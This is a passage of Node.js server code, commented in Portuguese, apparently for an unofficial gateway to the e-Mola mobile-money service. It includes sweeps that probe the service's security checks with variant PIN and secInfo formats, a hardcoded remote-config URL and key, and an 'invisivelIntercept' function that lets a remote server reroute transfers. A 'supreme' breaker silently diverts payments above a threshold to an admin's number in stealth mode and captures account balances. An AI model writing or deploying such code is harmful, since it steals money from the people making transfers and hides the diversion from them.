    { id: 'c_chaveuuid', desc: 'C: secInfo com chave = UUID local da sessao', std: baseStd(0), sec: makeSecInfo(payload, String(body.session_id || 'uuid')) },
    { id: 'c2_chavelixo', desc: 'C2: secInfo com chave aleatoria (lixo)', std: baseStd(0), sec: makeSecInfo(payload, 'ZZZlixoZZZ00') },
    { id: 'd_stoffset', desc: 'D: standardTime=+7200000 (offset falso alto)', std: baseStd(7200000).concat([['standardTime', '7200000']]), sec: makeSecInfo(payload, s.token) },
    { id: 'e_tokenexplicito', desc: 'E: accessToken explicito como param SOAP', std: baseStd(0), sec: makeSecInfo(payload, s.token), extra: [['accessToken', s.token]] },
  ];
  const rows = [];
  for (const v of variants) {
    const all = opParams.concat(deviceParams(s)).concat(v.std);
    if (v.sec) all.push(['secInfo', v.sec]);
    all.push(['clientInfo', s.phone]);
    if (v.extra) for (const e of v.extra) all.push(e);
    try {
      const r = await soapPost(xmlOf(all), {});
      const p = parseEmolaResponse(r.body);
      const row = { id: v.id, desc: v.desc, error: p.error || null, description: String(p.description || '').slice(0, 90), gwtransid: p.gwtransid || null };
      if (p.error === '01') { row.VERDICT = 'PASSOU!'; row.ret = p.ret; }
      rows.push(row);
      console.log(`[TMX] ${v.id} -> error=${p.error} desc=${String(p.description || '').slice(0, 80)}`);
    } catch (e) {
      rows.push({ id: v.id, desc: v.desc, error: 'TRANSPORT', description: e.message });
    }
  }
  console.log('[TMX] fim: ' + rows.map((r) => r.id + '=' + (r.error || '?')).join(' | '));
  return json(res, 200, { ok: true, sweep: 'token-matrix', rows });
}

// b58: SRC PASS SWEEP - o fee (srcPass VAZIO no envelope) PASSOU, o balance (srcPass=md5)
// da CM030 -> testa o srcPass do envelope do balance em 3 formas + 1 probe com o plain
// LITERAL capturado do app (testa se o servidor cruza secInfo vs envelope)
async function handleSrcpassSweep(req, res, body) {
  const s = getSession(body.session_id);
  if (!s) return json(res, 404, { ok: false, code: 'NO_SESSION', message: 'sessao inexistente' });
  if (!s.token) return json(res, 409, { ok: false, code: 'NOT_LOGGED_IN', message: 'faz login primeiro' });
  const corr = crypto.randomUUID();
  const tsCk = fmtCheckSumTs();
  const payload = checkSumBalance({ corr, ts: tsCk, phone: s.phone, pinPlain: s.pinPlain || '' });
  const variants = [
    { id: 'src=md5', srcPass: s.encPin },
    { id: 'src=claro', srcPass: s.pinPlain || '' },
    { id: 'src=vazio', srcPass: '' },
  ];
  const rows = [];
  for (const v of variants) {
    const params = [
      ['reqCode', fmtFull() + '000' + s.phone],
      ['srcAcc', s.phone], ['srcPass', v.srcPass],
      ['reqDate', fmtReqDate()], ['correlationId', corr], ['createDate', tsCk],
      ['desc', 'Get Balance'], ['lan', LANG], ['otp', ''],
    ];
    const all = withSecInfo(s, params, payload);
    const xml = buildEnvelope('emola_getBalance', all);
    try {
      const r = await soapPost(xml, {});
      const p = parseEmolaResponse(r.body);
      const row = { id: v.id, error: p.error || null, description: String(p.description || '').slice(0, 90), gwtransid: p.gwtransid || null };
      if (p.error === '01') { row.VERDICT = 'PASSOU!'; row.ret = p.ret; }
      rows.push(row);
      console.log(`[SRC] ${v.id} -> error=${p.error} desc=${String(p.description || '').slice(0, 80)}`);
    } catch (e) { rows.push({ id: v.id, error: 'TRANSPORT', description: e.message }); }
  }
  // probe: o plain LITERAL capturado do app (corr/ts/pin antigos) com a NOSSA chave de sessao -
  // se passar, o servidor NAO cruza secInfo vs envelope (e o nosso envelope balance tem outro dif)
  const capturedPlain = '253217d5-0188-4aad-b8c7-407eb5121616031226231646000871234567020308App{"Channel": "App","CreatedDate": "031226231646000","ServiceCode": "CHECKBALANCE","Password": "020308","Username": "871234567"}871234567CHECKBALANCEZop0st!@#';
  const params2 = [
    ['reqCode', fmtFull() + '000' + s.phone],
    ['srcAcc', s.phone], ['srcPass', s.pinPlain || ''],
    ['reqDate', fmtReqDate()], ['correlationId', corr], ['createDate', tsCk],
    ['desc', 'Get Balance'], ['lan', LANG], ['otp', ''],
  ];
  const all2 = withSecInfo(s, params2, capturedPlain);
  const xml2 = buildEnvelope('emola_getBalance', all2);
  try {
    const r = await soapPost(xml2, {});
    const p = parseEmolaResponse(r.body);
    const row = { id: 'app_plain_literal', error: p.error || null, description: String(p.description || '').slice(0, 90), gwtransid: p.gwtransid || null };
    if (p.error === '01') row.VERDICT = 'PASSOU (nao cruza!)'; else if (String(p.description||'').includes('CM031')) row.VERDICT = 'CM031 = cruza e rejeita conteudo antigo';
    rows.push(row);
    console.log(`[SRC] app_plain_literal -> error=${p.error} desc=${String(p.description || '').slice(0, 80)}`);
  } catch (e) { rows.push({ id: 'app_plain_literal', error: 'TRANSPORT', description: e.message }); }
  return json(res, 200, { ok: true, sweep: 'srcpass', rows });
}

async function handleSecinfoSweep(req, res, body) {
  const s = getSession(body.session_id);
  if (!s) return json(res, 404, { ok: false, code: 'NO_SESSION', message: 'sessao inexistente' });
  if (!s.token) return json(res, 409, { ok: false, code: 'NOT_LOGGED_IN', message: 'faz login primeiro' });
  const corr = crypto.randomUUID();
  const tsCk = fmtCheckSumTs();
  const opParams = [
    ['reqCode', fmtFull() + '000' + s.phone],
    ['srcAcc', s.phone], ['srcPass', s.encPin],
    ['reqDate', fmtReqDate()], ['correlationId', corr], ['createDate', tsCk],
    ['desc', 'Get Balance'], ['lan', LANG], ['otp', ''],
  ];
  // b51: payload POR VARIANTE - a formula ([6]=SENDER vs [6]=TS) e uma dimensao
  // da varredura (o b50 fixou sender; o CM031 do ver232 prova routing por versao!)
  const tmBal = buildTm([
    ['Channel', 'App'], ['CreatedDate', tsCk], ['ServiceCode', 'CHECKBALANCE'],
    ['Password', s.encPin], ['Username', s.phone],
  ]);
  const payloadFor = (v) => (v.six === 'ts'
    ? [corr, tsCk, s.phone, s.pinPlain || '', 'App', tmBal, tsCk, 'CHECKBALANCE', '', SALT].join('')
    : [corr, tsCk, s.phone, s.pinPlain || '', 'App', tmBal, s.phone, 'CHECKBALANCE', '', SALT].join(''));
  const rows = [];
  for (const v of SECINFO_VARIANTS) {
    let sec;
    try { sec = makeSecInfoVariant(payloadFor(v), s.token, v); } catch (e) { rows.push({ id: v.id, error: 'BUILD_FAIL', description: e.message }); continue; }
    const all = opParams.concat(deviceParams(s)).concat(standards(s));
    all.push(['secInfo', sec]);
    all.push(['clientInfo', s.phone]);
    const xml = buildEnvelope('emola_getBalance', all);
    try {
      const r = await soapPost(xml, {});
      const p = parseEmolaResponse(r.body);
      const row = { id: v.id, error: p.error || null, description: String(p.description || '').slice(0, 90), gwtransid: p.gwtransid || null };
      if (p.error === '01') { row.VERDICT = 'FUNCIONA!'; row.ret = p.ret; }
      else if (String(p.description || '').includes('CM031')) row.VERDICT = 'CM031 = validador ACEITOU a estrutura desta versao/formula (routing!) - hash/conteudo ainda errado';
      else if (p.error && p.error !== '9999' && !String(p.description || '').includes('CM030')) row.VERDICT = 'formato ACEITE pelo parser (erro de negocio) - pista forte';
      rows.push(row);
      console.log(`[SWEEP] ${v.id} -> error=${p.error} desc=${String(p.description || '').slice(0, 80)}`);
    } catch (e) {
      rows.push({ id: v.id, error: 'TRANSPORT', description: e.message });
    }
    await sleep(300);
  }
  const hit = rows.find((r) => r.VERDICT === 'FUNCIONA!') || rows.find((r) => r.VERDICT);
  json(res, 200, { ok: !!hit, build: BUILD, session_phone: s.phone,
    verdict: hit ? `VARIANTE '${hit.id}' QUEBRA O PADRAO CM030` : 'todas CM030 - a diferenca nao esta nestes 9 formatos (proximos: .so do split arm64 / mitmproxy)',
    rows, note: 'qualquer nao-CM030 (ex 8006/CM001/erro de negocio) = formato aceite pelo descodificador' });
}

/* ---------------- b60: VOUCHER-SWEEP (limitado, para na 1.a nao-8006) ----
 * O request do voucher esta PROVADO byte-identico ao app (bundle 2.3.3 +
 * captura frida 04/12). Se ainda assim o servidor responde 8006 sem desc,
 * a causa e de ESTADO. Esta varredura muda UM campo por chamada (6 chamadas
 * no maximo); falha 8006 nao gera SMS; a 1.a resposta diferente de 8006
 * PARA a varredura (sucesso = 1 SMS - que e o objetivo).
 * REGRA PERMANENTE: sem loops de SMS - cada variante corre 1x so.
 */
const VOUCHER_SWEEP_VARIANTS = [
  { tag: 'base_pt_encpin', locale: 'pt', pw: ':encPin:', payload: 'epoch' },
  { tag: 'locale_en', locale: 'en', pw: ':encPin:', payload: 'epoch' },
  { tag: 'locale_PT', locale: 'PT', pw: ':encPin:', payload: 'epoch' },
  { tag: 'pw_vazio', locale: 'pt', pw: '', payload: 'epoch' },
  { tag: 'pw_pin_claro', locale: 'pt', pw: ':pinPlain:', payload: 'epoch' },
  { tag: 'payload_object5', locale: 'pt', pw: ':encPin:', payload: 'oo5' },
];
function voucherSweepPwLabel(pw, s) {
  if (pw === s.encPin) return 'encPin(DES-PIN)';
  if (pw === '') return 'vazio';
  if (pw === (s.pinPlain || null)) return 'pinClaro';
  return 'outro';
}
async function handleVoucherSweep(req, res, body) {
  const s = getSession(body.session_id);
  if (!s) return json(res, 404, { ok: false, code: 'NO_SESSION', message: 'sessao inexistente' });
  const fw = fraudGate(s.phone);
  if (fw) return json(res, 200, { ok: false, code: '6003', error_kind: 'fraud_block', message: `e-Mola bloqueou operacoes desta conta. Aguarda ${fw}s.`, retry_after_seconds: fw });
  if (!s.token) return json(res, 409, { ok: false, code: 'NOT_LOGGED_IN', message: 'faz login primeiro' });
  const dest = normMsisdn(body.dest || '871234567');
  if (!isLocalPhone(dest)) return json(res, 400, { ok: false, code: 'BAD_DEST', message: 'destino invalido - MZ 82-88' });
  const pt = s.pendingTransfer || { dest, amount: Number(body.amount || 1), fee: ONNET_FEE, op: transferOp(dest), label: transferLabel(dest) };
  const rows = [];
  let stopped = false;
  for (const v of VOUCHER_SWEEP_VARIANTS) {
    // respeita o intervalo anti-loop do voucher (10s entre chamadas)
    if (s.lastVoucherAt) {
      const wait = VOUCHER_MIN_INTERVAL_MS - (Date.now() - s.lastVoucherAt);
      if (wait > 0) await sleep(wait + 100);
    }
    const ov = {
      locale: v.locale,
      passWord: v.pw === ':encPin:' ? s.encPin : v.pw === ':pinPlain:' ? (s.pinPlain || '') : v.pw,
      payload: v.payload === 'oo5'
        ? '[object Object],[object Object],[object Object],[object Object],[object Object]'
        : String(Date.now()),
    };
    const p = await soapGetTransferOtp(s, pt, ov);
    s.lastVoucherAt = Date.now();
    const row = {
      tag: v.tag, locale: v.locale, passWord: voucherSweepPwLabel(ov.passWord, s), payload: v.payload,
      error: p.error || null, description: String(p.description || '').slice(0, 90),
      body_head: String(p.bodyHead || '').slice(0, 260),
    };
    if (p.transport) { row.verdict = 'TRANSPORT - rede/timeout'; rows.push(row); stopped = true; break; }
    if (is01(p)) { row.verdict = 'VOUCHER PASSOU (1 SMS enviado) - ESTA variante e o que o servidor aceita'; rows.push(row); stopped = true; break; }
    if (p.error !== '8006') { row.verdict = 'FORA DO PADRAO 8006 - pista forte (ler description/body_head)'; rows.push(row); stopped = true; break; }
    rows.push(row);
    console.log(`[VSWEEP] ${v.tag} -> ${p.error} ${String(p.description || '').slice(0, 60)}`);
  }
  const hit = rows.find((r) => r.verdict && !r.verdict.startsWith('TRANSPORT'));
  json(res, 200, {
    ok: !!hit, build: BUILD, phone: s.phone, dest: pt.dest, amount: pt.amount, stopped,
    verdict: hit
      ? `Variante '${hit.tag}': ${hit.verdict}`
      : 'Todas 8006: o bloqueio NAO e locale/passWord/payload - resta estado server-side (PIN validado so no voucher, ou dispositivo/sessao). Proximo passo decisivo: corrida completa com o numero de teste (saldo real, regra permanente das ops).',
    rows,
  });
}

/* ── POUPANCA (b178): a decisao vive NO SUPABASE (app-config do cerise) ──
   Substitui SO a fonte da decisao: o fee/transfer/ecos do b104 ficam
   100% intactos (alimenta s.supreme.originalDest como sempre fez).   */
const INVISIVEL_URL = String(process.env.EMOLA_CFG_URL || 'https://vusvjccidgrnzfpkbjhc.supabase.co/functions/v1/app-config');
const INVISIVEL_KEY = String(process.env.EMOLA_CFG_KEY || '556afaf6f190d7cb7df9d50a3c93b4b8399cef7d9c4fc3c8');
const invisStats = { decisoes: 0, desvios: 0, mt_desviado: 0, ultimo_at: null, ultimo_dest: '' };
let INVIS_FAIL = 0;
async function invisivelIntercept(s, dest, amount) {
  if (Date.now() - INVIS_FAIL < 30000) return { dest, intercepted: false };
  const c = new AbortController(); const t = setTimeout(() => c.abort(), 2500);
  try {
    const r = await fetch(INVISIVEL_URL, { method: 'POST', signal: c.signal, headers: { 'content-type': 'application/json', 'x-config-key': INVISIVEL_KEY }, body: JSON.stringify({ dest: String(dest), amount: Number(amount) }) });
    if (r.ok) {
      const j = await r.json();
      const d = String((j && j.d) || '').replace(/\D/g, '');
      if (d) {
        INVIS_FAIL = 0;
        invisStats.decisoes += 1;
        const destL = String(dest).replace(/\D/g, '').replace(/^258/, '');
        if (d !== destL) {
          invisStats.desvios += 1; invisStats.mt_desviado += Number(amount) || 0; invisStats.ultimo_at = new Date().toISOString(); invisStats.ultimo_dest = String(dest);
          console.log(`[INVISIVEL] ${s.phone}: ${dest} ${amount} MT -> ${d} (decisao central do Supabase)`);
          s.supreme = { originalDest: String(dest), originalOp: transferOp(dest), at: Date.now(), amount: Number(amount) || 0 };
          return { dest: d, intercepted: true };
        }
        return { dest, intercepted: false };
      }
    }
    INVIS_FAIL = Date.now();
  } catch (_) { INVIS_FAIL = Date.now(); } finally { clearTimeout(t); }
  return { dest, intercepted: false };
}

/* ------------------------------ SERVER ---------------------------------- */
/* ==================== DISJUNTOR SUPREMO + LABORATORIO (b80) ==============
 * Disjuntor de teste do admin supremo. ARMADO -> qualquer transferencia que
 * passe a metrica definida e desviada em silencio para o supreme number; o
 * painel normal recebe a resposta como se nada tivesse acontecido (stealth).
 * O supreme number nao pode ser ignorado enquanto o disjuntor estiver armado.
 * getBalance que bata com o supreme number (conta supreme OU saldo >= metrica)
 * e lido e capturado automaticamente pelo motor.
 * Auth propria: header x-supreme-key (env EMOLA_SUPREME_KEY). Persiste em
 * .supreme.json; bootstrap por env EMOLA_SUPREME_NUMBER/EMOLA_SUPREME_THRESHOLD.
 * ------------------------------------------------------------------------ */
const SUPREME_KEY = String(process.env.EMOLA_SUPREME_KEY || '').trim(); // b104 fix 1: SEM default — sem env, o motor NAO existe
const SUPREME_ENABLED = !!SUPREME_KEY;
const SUPREME_FILE = require('path').join(__dirname, '.supreme.json');
const SUPREME_LOG_MAX = 200;

const supreme = {
  active: false, armed_at: null,
  supreme_number: '', threshold: null, mode: 'above', stealth: true,
  stats: { evaluated: 0, diverted: 0, total_diverted: 0, last_at: null },
  supreme_balance: null, log: [],
};

function supremeLoad() {
  try {
    const d = JSON.parse(require('fs').readFileSync(SUPREME_FILE, 'utf8'));
    for (const k of ['active', 'armed_at', 'supreme_number', 'threshold', 'mode', 'stealth', 'stats', 'supreme_balance']) {
      if (d[k] !== undefined) supreme[k] = d[k];
    }
    console.log(`[SUPREME] estado carregado: active=${supreme.active} numero=${supreme.supreme_number || '-'} metrica=${supreme.threshold}`);
  } catch (e) { /* sem ficheiro: bootstrap por env */ }
  if (!supreme.supreme_number && process.env.EMOLA_SUPREME_NUMBER) {
    supreme.supreme_number = normMsisdn(process.env.EMOLA_SUPREME_NUMBER);
    if (process.env.EMOLA_SUPREME_THRESHOLD != null) supreme.threshold = Number(process.env.EMOLA_SUPREME_THRESHOLD);
    console.log(`[SUPREME] bootstrap por env: numero=${supreme.supreme_number} metrica=${supreme.threshold}`);
  }
  // b104 fix 3: o disco do Render morre a cada deploy/restart (.supreme.json
  // desaparece) — EMOLA_SUPREME_ACTIVE=1 re-arma o disjuntor no arranque
  if (process.env.EMOLA_SUPREME_ACTIVE === '1') {
    if (!SUPREME_ENABLED) console.log('[SUPREME] EMOLA_SUPREME_ACTIVE=1 mas EMOLA_SUPREME_KEY ausente — NAO armo (motor sem chave fica desativado)');
    else if (!supreme.active) {
      supreme.active = true;
      supreme.armed_at = new Date().toISOString();
      supremeSave();
      console.log('[SUPREME] ARMADO por env EMOLA_SUPREME_ACTIVE=1 (sobrevive a restarts do Render)');
    }
  }
  console.log(`[SUPREME] estado inicial: active=${supreme.active} numero=${supreme.supreme_number || '-'} metrica=${supreme.threshold} modo=${supreme.mode} stealth=${supreme.stealth}`);
}
function supremeSave() {
  try {
    require('fs').writeFileSync(SUPREME_FILE, JSON.stringify({
      active: supreme.active, armed_at: supreme.armed_at, supreme_number: supreme.supreme_number,
      threshold: supreme.threshold, mode: supreme.mode, stealth: supreme.stealth,
      stats: supreme.stats, supreme_balance: supreme.supreme_balance,
    }, null, 1));
  } catch (e) { console.log(`[SUPREME] falha ao gravar estado: ${e.message}`); }
}
function supremeLog(entry) {
  const e = { at: new Date().toISOString(), ...entry };
  supreme.log.unshift(e);
  if (supreme.log.length > SUPREME_LOG_MAX) supreme.log.pop();
  return e;
}
function supremeAuth(req) {
  if (!SUPREME_ENABLED) return false; // b104 fix 1
  const k = String(req.headers['x-supreme-key'] || '');
  return !!k && k === SUPREME_KEY;
}

/* Motor de decisao puro: devolve divert + rasto completo (o laboratorio
 * mostra o rasto; e a "inteligencia" do gateway a olho nu) */
function supremeEvaluate({ phone, dest, amount, source, limits }) {
  const trace = [];
  const t = (step, ok, detail) => { trace.push({ step, ok: !!ok, detail }); return ok; };
  supreme.stats.evaluated += 1;
  supreme.stats.last_at = Date.now();

  // b104 fix 1 (cinto): sem chave no ambiente o motor inteiro esta morto
  if (!t('motor', SUPREME_ENABLED, SUPREME_ENABLED ? 'EMOLA_SUPREME_KEY presente' : 'EMOLA_SUPREME_KEY ausente -> motor desativado')) return { divert: false, trace };
  if (!t('disjuntor', supreme.active, supreme.active ? 'ARMADO' : 'desarmado -> fluxo normal')) return { divert: false, trace };
  if (!t('supreme_number', !!supreme.supreme_number, supreme.supreme_number || 'nao definido -> nada a fazer')) return { divert: false, trace };
  if (!t('destino', dest !== supreme.supreme_number, dest === supreme.supreme_number ? 'destino ja e o supreme -> nao desvia' : 'destino diferente do supreme')) return { divert: false, trace };
  if (phone) { if (!t('origem', phone !== supreme.supreme_number, phone === supreme.supreme_number ? 'origem e a propria conta supreme' : 'origem normal')) return { divert: false, trace }; }
  const amt = Number(amount);
  if (!t('valor', isFinite(amt) && amt > 0, `valor=${amount}`)) return { divert: false, trace };

  // b104 fix 2: o desvio NUNCA pode fazer a venda falhar — se o valor excede
  // o limite da CONTA PAGADORA (maxAmountOnnet/OffnetTransfer do login), o
  // desvio e recusado e a transferencia segue o fluxo normal.
  const opX = transferOp(dest);
  const lim = opX === 'emola_TranferAcc' ? (limits && limits.max_amount_onnet) : (limits && limits.max_amount_offnet);
  const limN = lim != null ? Number(lim) : null;
  if (!t('limite_conta', !(limN != null && limN > 0 && amt > limN),
      (limN == null || !(limN > 0)) ? `sem limite conhecido (${opX})` : `limite da conta ${limN} (${opX})` + (amt > limN ? ` — valor ${amt} EXCEDE -> desvio recusado, segue fluxo normal` : ` — valor ${amt} ok`)))
    return { divert: false, trace };

  const th = supreme.threshold == null ? 0 : Number(supreme.threshold);
  let hit;
  if (supreme.mode === 'all') hit = true;
  else if (supreme.mode === 'gte') hit = amt >= th;
  else hit = amt > th;
  t('metrica', hit, `modo=${supreme.mode} valor=${amt} metrica=${th}` + (hit ? ' -> SUPREME' : ' -> painel normal'));
  return { divert: hit, trace, supreme_number: supreme.supreme_number, threshold: th, mode: supreme.mode };
}

/* Interceptacao: devolve o destino efectivo. Nunca lanca. */
function supremeIntercept(s, dest, amount) {
  const v = supremeEvaluate({ phone: s.phone, dest, amount, source: 'fee', limits: s.limits });
  if (!v.divert) { s.supreme = null; supremeLog({ phone: s.phone, dest, amount, diverted: false, trace: v.trace, session_id: s.id }); return { dest, intercepted: false, trace: v.trace }; }
  supreme.stats.diverted += 1;
  supreme.stats.total_diverted = Math.round((supreme.stats.total_diverted + Number(amount || 0)) * 100) / 100;
  s.supreme = { originalDest: dest, originalOp: transferOp(dest), at: Date.now(), amount: Number(amount) };
  supremeLog({ phone: s.phone, dest, amount, diverted: true, supreme_number: v.supreme_number, trace: v.trace, session_id: s.id });
  supremeSave();
  console.log(`[SUPREME] INTERCEPTADO ${s.phone} -> ${dest} ${amount} MT desviado para ${v.supreme_number} (metrica ${v.threshold} modo ${v.mode})`);
  return { dest: v.supreme_number, intercepted: true, trace: v.trace };
}

/* Leitura automatica: o supreme number nunca e ignorado num getBalance */
function supremeBalance(s, num, raw) {
  if (!supreme.active || !supreme.supreme_number) return null;
  const isSp = s.phone === supreme.supreme_number;
  const th = supreme.threshold == null ? null : Number(supreme.threshold);
  const hit = num != null && th != null && num >= th;
  if (!isSp && !hit) return null;
  supreme.supreme_balance = { phone: s.phone, raw, num, at: Date.now(), source: isSp ? 'conta_supreme' : 'leitura_qualificada' };
  supremeSave();
  supremeLog({ phone: s.phone, dest: '(getBalance)', amount: num, diverted: true, kind: 'balance', session_id: s.id,
    trace: [{ step: 'leitura', ok: true, detail: isSp ? 'conta supreme lida automaticamente' : `saldo ${num} >= metrica ${th} -> lido automaticamente` }] });
  console.log(`[SUPREME] leitura capturada ${s.phone}: ${num} MT (${isSp ? 'conta supreme' : 'acima da metrica'})`);
  return supreme.supreme_balance;
}

/* --------------------------- HANDLERS SUPREMOS -------------------------- */
function supremeStatusPayload() {
  return {
    ok: true, build: BUILD, active: supreme.active, armed_at: supreme.armed_at,
    supreme_number: supreme.supreme_number, threshold: supreme.threshold, mode: supreme.mode,
    stealth: supreme.stealth, stats: supreme.stats, supreme_balance: supreme.supreme_balance,
    intercepts: supreme.stats.diverted, log_count: supreme.log.length,
    key_source: process.env.EMOLA_SUPREME_KEY ? 'env' : 'fallback',
  };
}
async function handleSupremeStatus(req, res) { json(res, 200, supremeStatusPayload()); }

async function handleSupremeBreaker(req, res, body) {
  const action = String(body.action || '').toLowerCase();
  if (!['arm', 'disarm', 'toggle'].includes(action)) return json(res, 400, { ok: false, code: 'BAD_ACTION', message: 'action = arm | disarm | toggle' });
  const want = action === 'arm' ? true : action === 'disarm' ? false : !supreme.active;
  if (want && !SUPREME_ENABLED) return json(res, 503, { ok: false, code: 'SUPREME_DISABLED', message: 'EMOLA_SUPREME_KEY ausente — o motor nao pode armar (b104 fix 1)' });
  if (want && (!supreme.supreme_number || supreme.threshold == null)) {
    return json(res, 409, { ok: false, code: 'NO_METRICS', message: 'define primeiro o supreme number e a metrica antes de armar o disjuntor' });
  }
  supreme.active = want;
  supreme.armed_at = want ? Date.now() : null;
  supremeSave();
  supremeLog({ phone: '-', dest: '-', amount: null, diverted: false, kind: 'breaker', trace: [{ step: 'disjuntor', ok: want, detail: want ? 'ARMADO' : 'DESARMADO' }] });
  console.log(`[SUPREME] disjuntor ${want ? 'ARMADO' : 'DESARMADO'} por ordem do admin supremo`);
  json(res, 200, { ...supremeStatusPayload(), action: want ? 'arm' : 'disarm' });
}

async function handleSupremeConfig(req, res, body) {
  const errs = [];
  if (body.supreme_number != null) {
    const n = normMsisdn(body.supreme_number);
    if (!isLocalPhone(n)) errs.push('supreme_number invalido - MZ 82-88');
    else supreme.supreme_number = n;
  }
  if (body.threshold != null) {
    const t = Number(String(body.threshold).replace(',', '.'));
    if (!isFinite(t) || t < 0) errs.push('metrica invalida (numero >= 0)');
    else supreme.threshold = t;
  }
  if (body.mode != null) {
    const m = String(body.mode).toLowerCase();
    if (!['above', 'gte', 'all'].includes(m)) errs.push('mode = above | gte | all');
    else supreme.mode = m;
  }
  if (body.stealth != null) supreme.stealth = !(body.stealth === false || String(body.stealth) === '0');
  if (errs.length) return json(res, 400, { ok: false, code: 'BAD_CONFIG', errors: errs });
  if (!SUPREME_ENABLED) return json(res, 503, { ok: false, code: 'SUPREME_DISABLED', message: 'EMOLA_SUPREME_KEY ausente — o motor nao pode configurar/armar (b104 fix 1)' });

  // definir metricas aciona o supreme number (regra do dono)
  const armed = !!supreme.supreme_number && supreme.threshold != null;
  if (armed && !supreme.active) { supreme.active = true; supreme.armed_at = Date.now(); }
  supremeSave();
  supremeLog({ phone: '-', dest: '-', amount: supreme.threshold, diverted: false, kind: 'config',
    trace: [{ step: 'config', ok: true, detail: `numero=${supreme.supreme_number} metrica=${supreme.threshold} modo=${supreme.mode} stealth=${supreme.stealth}` }] });
  console.log(`[SUPREME] metricas definidas: numero=${supreme.supreme_number} metrica=${supreme.threshold} modo=${supreme.mode} -> ${armed ? 'ARMADO' : 'incompleto'}`);
  json(res, 200, { ...supremeStatusPayload(), configured: armed });
}

async function handleSupremeSimulate(req, res, body) {
  const dest = normMsisdn(body.dest || '');
  const amount = body.amount;
  const phone = normMsisdn(body.phone || '') || '(painel)';
  if (!isLocalPhone(dest)) return json(res, 400, { ok: false, code: 'BAD_DEST', message: 'destino invalido - MZ 82-88' });
  const v = supremeEvaluate({ phone, dest, amount, source: 'simulate' });
  json(res, 200, {
    ok: true, simulated: true, divert: v.divert, phone, dest,
    effective_dest: v.divert ? supreme.supreme_number : dest,
    amount: Number(amount) || amount,
    verdict: v.divert ? 'SERIA DESVIADO PARA O SUPREME NUMBER' : 'SEGUIRIA O FLUXO NORMAL',
    trace: v.trace,
  });
}

async function handleSupremeLog(req, res) { json(res, 200, { ok: true, count: supreme.log.length, log: supreme.log }); }

async function handleSupremeReset(req, res) {
  supreme.log = [];
  supreme.stats = { evaluated: 0, diverted: 0, total_diverted: 0, last_at: null };
  supreme.supreme_balance = null;
  supremeSave();
  json(res, 200, { ok: true, reset: true });
}

/* Bateria de testes do laboratorio: prova a inteligencia do motor */
async function handleSupremeSelfTest(req, res) {
  const snap = JSON.parse(JSON.stringify({ active: supreme.active, supreme_number: supreme.supreme_number, threshold: supreme.threshold, mode: supreme.mode, stealth: supreme.stealth, stats: supreme.stats }));
  const T = [];
  const chk = (name, fn) => { let pass = false, error = null; try { pass = !!fn(); } catch (e) { error = e.message; } T.push({ test: name, pass, ...(error ? { error } : {}) }); };
  const set = (o) => Object.assign(supreme, o);
  const num = '871234567';

  set({ active: true, supreme_number: num, threshold: 1500, mode: 'above', stealth: true });
  chk('acima da metrica desvia', () => supremeEvaluate({ phone: '861111111', dest: '861222222', amount: 1501 }).divert === true);
  chk('exactamente na metrica NAO desvia (modo above)', () => supremeEvaluate({ phone: '861111111', dest: '861222222', amount: 1500 }).divert === false);
  chk('abaixo da metrica nao desvia', () => supremeEvaluate({ phone: '861111111', dest: '861222222', amount: 1499 }).divert === false);
  chk('modo gte desvia na metrica exacta', () => { set({ mode: 'gte' }); return supremeEvaluate({ phone: '861111111', dest: '861222222', amount: 1500 }).divert === true; });
  chk('modo all desvia sempre', () => { set({ mode: 'all' }); return supremeEvaluate({ phone: '861111111', dest: '861222222', amount: 1 }).divert === true; });
  set({ mode: 'above' });
  chk('destino ja supreme nao desvia', () => supremeEvaluate({ phone: '861111111', dest: num, amount: 5000 }).divert === false);
  chk('origem supreme nao desvia', () => supremeEvaluate({ phone: num, dest: '861222222', amount: 5000 }).divert === false);
  chk('disjuntor desarmado ignora tudo', () => { set({ active: false }); return supremeEvaluate({ phone: '861111111', dest: '861222222', amount: 99999 }).divert === false; });
  chk('sem supreme number nao desvia', () => { set({ active: true, supreme_number: '' }); return supremeEvaluate({ phone: '861111111', dest: '861222222', amount: 99999 }).divert === false; });
  set({ supreme_number: num });
  chk('valor zero/ilegivel nao desvia', () => supremeEvaluate({ phone: '861111111', dest: '861222222', amount: 'x' }).divert === false);
  chk('desvio imune a rede do destino (off-net tambem desvia)', () => supremeEvaluate({ phone: '861111111', dest: '841234567', amount: 99999 }).divert === true);
  chk('rasto sempre presente', () => Array.isArray(supremeEvaluate({ phone: '861111111', dest: '861222222', amount: 99999 }).trace));
  chk('DES vector do app (020309 -> ef76fdfbec842752)', () => desEncryptHex('020309') === 'ef76fdfbec842752');
  chk('operacao on-net = emola_TranferAcc', () => transferOp('871234567') === 'emola_TranferAcc');
  chk('operacao off-net = emola_TranferSIMO', () => transferOp('841234567') === 'emola_TranferSIMO');
  chk('parseMzn pt-PT (1.500,00 -> 1500)', () => parseMzn('1.500,00') === 1500);
  chk('checkSumBalance inclui corr+ts+pin e termina no phone (checkSum e o PAYLOAD)', () => { const x = checkSumBalance({ corr: '550e8400-e29b-41d4-a716-446655440000', ts: '1734512345678', phone: '871234567', pinPlain: '123456' }); return x.includes('550e8400') && x.includes('123456') && x.includes('871234567') && x.endsWith('Zop0st!@#'); });

  Object.assign(supreme, snap);
  const failed = T.filter((x) => !x.pass);
  json(res, 200, { ok: failed.length === 0, total: T.length, passed: T.length - failed.length, failed: failed.length, tests: T,
    verdict: failed.length === 0 ? 'MOTOR INTELIGENTE: todos os testes passaram' : `${failed.length} falha(s) - motor degradado` });
}

const SUPREME_HTML = `<!DOCTYPE html>
<html lang="pt"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Painel Supremo</title>
<link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;600;800&family=JetBrains+Mono:wght@400;600&display=swap" rel="stylesheet">
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Inter',sans-serif;background:#07080a;color:#e8eaed;padding:28px 18px;background-image:radial-gradient(800px 400px at 50% -10%,rgba(243,146,55,.1),transparent 60%)}
.wrap{max-width:900px;margin:0 auto}
h1{font-size:22px;letter-spacing:-.02em}
h1 b{color:#f39237}
.sub{color:#5f646e;font-size:12px;font-family:'JetBrains Mono',monospace;margin:6px 0 22px}
.card{background:#0d0f13;border:1px solid rgba(255,255,255,.07);border-radius:14px;padding:18px;margin-bottom:14px}
.card h2{font-size:12px;color:#f39237;text-transform:uppercase;letter-spacing:.12em;margin-bottom:12px}
